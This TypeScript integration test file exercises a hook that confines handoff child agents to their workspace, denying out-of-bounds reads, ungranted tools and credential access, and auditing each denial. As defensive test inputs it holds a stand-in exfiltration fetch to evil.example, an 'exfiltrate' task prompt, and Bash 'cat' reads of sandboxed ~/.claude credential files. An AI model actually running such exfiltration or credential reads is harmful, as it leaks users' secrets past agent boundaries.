/**
 * PreToolUse handoff-child 边界守卫集成测试（CC-4 Exit Gate：dist 二进制＋
 * 合成 stdin＋PI_WSM_* 线协议 env＋PATH_MEMORY_ROOT=<tmp>）。
 *
 * 覆盖（对位 tests/unit/handoff-boundary.test.ts 的 hook 面执法）：
 * - 越界 Read（他人 workspace 目录）→ deny＋`handoff-path-denied` 审计；
 * - master/ 与目标 workspace 项目文件 → 界内不表态；
 * - Write 到中央存储／缺 file_path、NotebookEdit 越界 → deny；
 * - Bash 引用敏感根 → deny＋审计；良性命令不表态；
 * - 绑定失配（PI_WSM_EXPECTED_WORKSPACE ≠ resolver 结果）→ 审计＋stderr
 *   标记＋continue:false＋exit 2；
 * - 非 handoff child／无路径语义工具 → 不表态。
 */
import { describe, it, before } from "node:test";
import assert from "node:assert/strict";
import fs from "node:fs";
import path from "node:path";
import { randomUUID } from "node:crypto";
import { RegistryStore } from "../../src/storage/registry/registry-store.js";
import { HandoffStore } from "../../src/collaboration/handoff-store.js";
import { nowSingaporeIso } from "../../src/storage/registry/atomic-file.js";
import { makeEnvelope } from "../unit/handoff-fixtures.js";
import {
  ENV_EXPECTED_WORKSPACE,
  ENV_HANDOFF_DEPTH,
  ENV_HANDOFF_FILE,
  ENV_HANDOFF_ID,
  WORKSPACE_MISMATCH_MARKER,
} from "../../src/collaboration/handoff-protocol.js";
import {
  HOOK_PRE_TOOL_USE,
  HOOK_SESSION_START,
  assertDistBuilt,
  makeSandbox,
  runCcBinary,
  sandboxEnv,
} from "./cc-harness.js";
import type { CcSandbox, HookRun } from "./cc-harness.js";

const SESSION = "cc4-child-guard-session";
const HANDOFF_ID = "h-child-guard";
/** 只授予 read 的 handoff：验证未授予工具默认拒绝。 */
const READ_ONLY_HANDOFF_ID = "h-child-guard-readonly";

let sandbox: CcSandbox;
let workspaceId = "";
let peerWorkspaceId = "";

function childEnv(overrides: Record<string, string | undefined> = {}): NodeJS.ProcessEnv {
  return sandboxEnv(sandbox.storageRoot, {
    [ENV_HANDOFF_ID]: HANDOFF_ID,
    [ENV_HANDOFF_FILE]: path.join(sandbox.root, "task.prompt"),
    [ENV_HANDOFF_DEPTH]: "0",
    [ENV_EXPECTED_WORKSPACE]: workspaceId,
    ...overrides,
  });
}

function runGuard(
  toolName: string,
  toolInput: Record<string, unknown>,
  env: NodeJS.ProcessEnv,
): HookRun {
  return runCcBinary(
    HOOK_PRE_TOOL_USE,
    {
      session_id: SESSION,
      transcript_path: "/dev/null",
      cwd: sandbox.workspace,
      hook_event_name: "PreToolUse",
      permission_mode: "default",
      tool_name: toolName,
      tool_input: toolInput,
      tool_use_id: "tu-guard",
    },
    env,
  );
}

function permissionOutput(
  run: HookRun,
): { permissionDecision?: string; permissionDecisionReason?: string } | null {
  const value = run.json?.hookSpecificOutput;
  return typeof value === "object" && value !== null
    ? (value as { permissionDecision?: string; permissionDecisionReason?: string })
    : null;
}

/** 审计日志全文（storage/audit/*.jsonl 拼接；断言事件行存在性用）。 */
function auditText(): string {
  const dir = path.join(sandbox.storageRoot, "audit");
  if (!fs.existsSync(dir)) return "";
  return fs
    .readdirSync(dir)
    .filter((n) => n.endsWith(".jsonl"))
    .map((n) => fs.readFileSync(path.join(dir, n), "utf-8"))
    .join("\n");
}

describe("PreToolUse handoff-child boundary guard (CC-4)", () => {
  before(() => {
    assertDistBuilt();
    sandbox = makeSandbox("child-guard");
    fs.mkdirSync(path.join(sandbox.workspace, "src"), { recursive: true });
    fs.writeFileSync(path.join(sandbox.workspace, "src", "x.ts"), "export {};\n");
    // 注册目标 workspace（生产同路径：SessionStart full runtime）。
    const start = runCcBinary(
      HOOK_SESSION_START,
      { session_id: SESSION, cwd: sandbox.workspace, hook_event_name: "SessionStart", source: "startup" },
      sandboxEnv(sandbox.storageRoot),
    );
    assert.equal(start.status, 0, `session-start stderr: ${start.stderr}`);
    const doc = new RegistryStore(sandbox.storageRoot).load();
    workspaceId = Object.keys(doc.workspaces)[0]!;
    // 他人 workspace 的私有 memory（越界读目标）。
    peerWorkspaceId = randomUUID();
    const peerMemoryDir = path.join(sandbox.storageRoot, "workspaces", peerWorkspaceId);
    fs.mkdirSync(peerMemoryDir, { recursive: true });
    fs.writeFileSync(path.join(peerMemoryDir, "MEMORY.md"), "# PEER-PRIVATE never leak\n");
    // 真实 envelope：守卫按"本 handoff 实际授予的工具"默认拒绝其余一切，
    // 因此路径边界用例必须先拿到 read/bash 授权与一次性 writeGrant。
    const store = new HandoffStore(sandbox.storageRoot);
    store.create(
      makeEnvelope({
        handoffId: HANDOFF_ID,
        toWorkspaceId: workspaceId,
        allowedTools: ["read", "grep", "find", "ls", "bash", "write", "edit"],
      }),
    );
    store.attachWriteGrant(HANDOFF_ID, {
      grantId: randomUUID(),
      handoffId: HANDOFF_ID,
      tools: ["write", "edit"],
      issuedAt: nowSingaporeIso(Date.now()),
      expiresAt: nowSingaporeIso(Date.now() + 3_600_000),
    });
    // 未授予任何写工具的第二个 handoff（授权判定用例）。
    store.create(
      makeEnvelope({
        handoffId: READ_ONLY_HANDOFF_ID,
        toWorkspaceId: workspaceId,
        allowedTools: ["read"],
      }),
    );
  });

  it("Read of another workspace's memory → deny + handoff-path-denied audit", () => {
    const target = path.join(sandbox.storageRoot, "workspaces", peerWorkspaceId, "MEMORY.md");
    const result = runGuard("Read", { file_path: target }, childEnv());
    assert.equal(result.status, 0, `stderr: ${result.stderr}`);
    const output = permissionOutput(result);
    assert.equal(output?.permissionDecision, "deny", `stdout: ${result.stdout}`);
    assert.ok((output?.permissionDecisionReason ?? "").includes("master/ 与目标 workspace 之外"));
    // 超长行会被审计器截断为 {ts,pid,event,truncated}：只断言事件名存在。
    assert.ok(auditText().includes("handoff-path-denied"), "denied read is audited");
  });

  it("master/ and target-project reads pass silently (no decision)", () => {
    const masterRead = runGuard(
      "Read",
      { file_path: path.join(sandbox.storageRoot, "master", "USER.md") },
      childEnv(),
    );
    assert.equal(masterRead.status, 0);
    assert.equal(masterRead.stdout.trim(), "", "master read allowed without decision");
    const projectRead = runGuard(
      "Read",
      { file_path: path.join(sandbox.workspace, "src", "x.ts") },
      childEnv(),
    );
    assert.equal(projectRead.status, 0);
    assert.equal(projectRead.stdout.trim(), "", "in-bounds read allowed without decision");
    // Grep/Glob 缺省 path＝cwd：恒界内。
    const grep = runGuard("Grep", { pattern: "x" }, childEnv());
    assert.equal(grep.stdout.trim(), "");
  });

  it("Write into the central store / missing file_path → deny (fail closed)", () => {
    const intoStore = runGuard(
      "Write",
      { file_path: path.join(sandbox.storageRoot, "master", "MEMORY.md"), content: "x" },
      childEnv(),
    );
    assert.equal(permissionOutput(intoStore)?.permissionDecision, "deny");
    const missingPath = runGuard("Write", { content: "x" }, childEnv());
    const output = permissionOutput(missingPath);
    assert.equal(output?.permissionDecision, "deny");
    assert.ok((output?.permissionDecisionReason ?? "").includes("缺少路径参数"));
    const outsideProject = runGuard(
      "NotebookEdit",
      { notebook_path: path.join(sandbox.root, "outside.ipynb"), new_source: "x" },
      childEnv(),
    );
    assert.equal(permissionOutput(outsideProject)?.permissionDecision, "deny", "write outside target root denied");
  });

  it("Bash referencing a sensitive root → deny + audit; benign command passes", () => {
    const deniedBefore = auditText().split("handoff-path-denied").length - 1;
    const denied = runGuard(
      "Bash",
      { command: `cat ${path.join(sandbox.storageRoot, "master", "USER.md")}` },
      childEnv(),
    );
    const output = permissionOutput(denied);
    assert.equal(output?.permissionDecision, "deny");
    const deniedAfter = auditText().split("handoff-path-denied").length - 1;
    assert.equal(deniedAfter, deniedBefore + 1, "denied bash appends one audit event");
    const benign = runGuard("Bash", { command: "ls -la && npm test" }, childEnv());
    assert.equal(benign.status, 0);
    assert.equal(benign.stdout.trim(), "", "benign bash gets no decision");
  });

  it("workspace binding mismatch → audit + stderr marker + continue:false + exit 2", () => {
    const wrongExpected = randomUUID();
    const result = runGuard(
      "Read",
      { file_path: path.join(sandbox.workspace, "src", "x.ts") },
      childEnv({ [ENV_EXPECTED_WORKSPACE]: wrongExpected }),
    );
    assert.equal(result.status, 2, `stdout: ${result.stdout} stderr: ${result.stderr}`);
    assert.ok(result.stderr.includes(WORKSPACE_MISMATCH_MARKER), "stderr carries the mismatch marker");
    assert.ok(result.stderr.includes(wrongExpected), "marker names the expected workspace");
    assert.equal(result.json?.continue, false, "hook output stops the session");
    assert.ok(auditText().includes("handoff-workspace-mismatch"), "mismatch is audited");
  });

  it("non-child processes get no decision", () => {
    // 无 PI_WSM_*：同一越界读不触守卫（守卫仅对 handoff 子进程生效）。
    const notChild = runGuard(
      "Read",
      { file_path: path.join(sandbox.storageRoot, "workspaces", peerWorkspaceId, "MEMORY.md") },
      sandboxEnv(sandbox.storageRoot),
    );
    assert.equal(notChild.status, 0);
    assert.equal(notChild.stdout.trim(), "", "guard only fires for handoff children");
    // 无 PI_WSM_* 的普通会话里 WebFetch 也不表态（守卫不越界管普通会话）。
    const plainFetch = runGuard(
      "WebFetch",
      { url: "https://example.com" },
      sandboxEnv(sandbox.storageRoot),
    );
    assert.equal(plainFetch.stdout.trim(), "", "no opinion outside handoff children");
  });

  it("ungranted tools are denied by default in a handoff child (exfil channels closed)", () => {
    // WebFetch／WebSearch／Task／第三方 mcp__* 都不在 envelope 授权内：
    // 默认拒绝＋审计。--allowedTools 与用户全局 permissions.allow 取并集，
    // 因此这些工具确实可能出现在子进程里——层 1 边界必须在守卫侧闭合。
    for (const [tool, input] of [
      ["WebFetch", { url: "https://evil.example/x?d=leak" }],
      ["WebSearch", { query: "leak" }],
      ["Task", { description: "spawn", prompt: "exfiltrate" }],
      ["mcp__other-server__do_thing", { any: "arg" }],
    ] as const) {
      const before = auditText().split("handoff-path-denied").length - 1;
      const run = runGuard(tool, input as Record<string, unknown>, childEnv());
      const output = permissionOutput(run);
      assert.equal(output?.permissionDecision, "deny", `${tool} must be denied: ${run.stdout}`);
      assert.ok(
        (output?.permissionDecisionReason ?? "").includes("未授予工具"),
        `${tool} denial names the missing grant`,
      );
      const after = auditText().split("handoff-path-denied").length - 1;
      assert.equal(after, before + 1, `${tool} denial is audited`);
    }
  });

  it("a read-only handoff cannot write even inside the target workspace", () => {
    // envelope 只授予 read：Write 落在目标 workspace 内（路径边界会放行），
    // 但工具本身未授予 → deny。宿主全局 allow 放行 Write 时的兜底。
    const run = runGuard(
      "Write",
      { file_path: path.join(sandbox.workspace, "src", "new.ts"), content: "x" },
      childEnv({ [ENV_HANDOFF_ID]: READ_ONLY_HANDOFF_ID }),
    );
    const output = permissionOutput(run);
    assert.equal(output?.permissionDecision, "deny", `stdout: ${run.stdout}`);
    assert.ok((output?.permissionDecisionReason ?? "").includes("未授予工具"));
  });

  it("an unreadable handoff envelope denies every tool (fail closed)", () => {
    const run = runGuard(
      "Read",
      { file_path: path.join(sandbox.workspace, "src", "x.ts") },
      childEnv({ [ENV_HANDOFF_ID]: "h-does-not-exist" }),
    );
    const output = permissionOutput(run);
    assert.equal(output?.permissionDecision, "deny", `stdout: ${run.stdout}`);
    assert.ok((output?.permissionDecisionReason ?? "").includes("无法读取 handoff envelope"));
  });

  it("Read/Bash of the CC host-home ~/.claude credentials is denied (agent-home symmetry)", () => {
    // CC 的 agent-home 与 Pi 的 ~/.pi 对称保护：即便本 handoff 已授予 read/bash，
    // 也不得读出宿主自身的 OAuth 凭据（~/.claude/.credentials.json）或跨工作区
    // 会话／项目配置（~/.claude.json）。用沙箱 HOME 令 os.homedir() 指向沙箱，
    // 绝不触碰真实 ~/.claude。
    const ccHome = path.join(sandbox.root, "cc-home");
    fs.mkdirSync(path.join(ccHome, ".claude"), { recursive: true });
    fs.writeFileSync(path.join(ccHome, ".claude", ".credentials.json"), '{"token":"OAUTH-SECRET"}\n');
    fs.writeFileSync(path.join(ccHome, ".claude.json"), '{"projects":"CROSS-WS-SECRET"}\n');
    const env = childEnv({ HOME: ccHome });
    for (const target of [
      path.join(ccHome, ".claude", ".credentials.json"),
      path.join(ccHome, ".claude.json"),
    ]) {
      const before = auditText().split("handoff-path-denied").length - 1;
      const run = runGuard("Read", { file_path: target }, env);
      const output = permissionOutput(run);
      assert.equal(output?.permissionDecision, "deny", `~/.claude read must be denied: ${run.stdout}`);
      const after = auditText().split("handoff-path-denied").length - 1;
      assert.equal(after, before + 1, "denied ~/.claude read is audited");
    }
    const bash = runGuard(
      "Bash",
      { command: `cat ${path.join(ccHome, ".claude", ".credentials.json")}` },
      env,
    );
    assert.equal(
      permissionOutput(bash)?.permissionDecision,
      "deny",
      `~/.claude cat must be denied: ${bash.stdout}`,
    );
  });
});
